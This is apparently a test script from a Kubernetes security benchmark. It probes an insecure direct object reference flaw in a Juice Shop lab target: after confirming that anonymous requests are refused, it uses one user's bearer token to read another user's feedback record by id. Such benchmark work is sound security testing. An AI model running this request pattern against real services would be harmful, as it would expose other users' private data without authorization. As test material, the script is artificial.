#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# IDOR: user_b reads user_a's feedback object by id.
set -eu
B=${BASE:-http://juice:3000}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/api/Feedbacks/$TARGET_FEEDBACK_ID")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
curl -sS --max-time 10 -o /dev/null "$B/api/Products/1" -H "Authorization: Bearer $USER_B_TOKEN"
echo 'CONTROL_OK'
curl -sS --max-time 10 "$B/api/Feedbacks/$TARGET_FEEDBACK_ID" -H "Authorization: Bearer $USER_B_TOKEN"; echo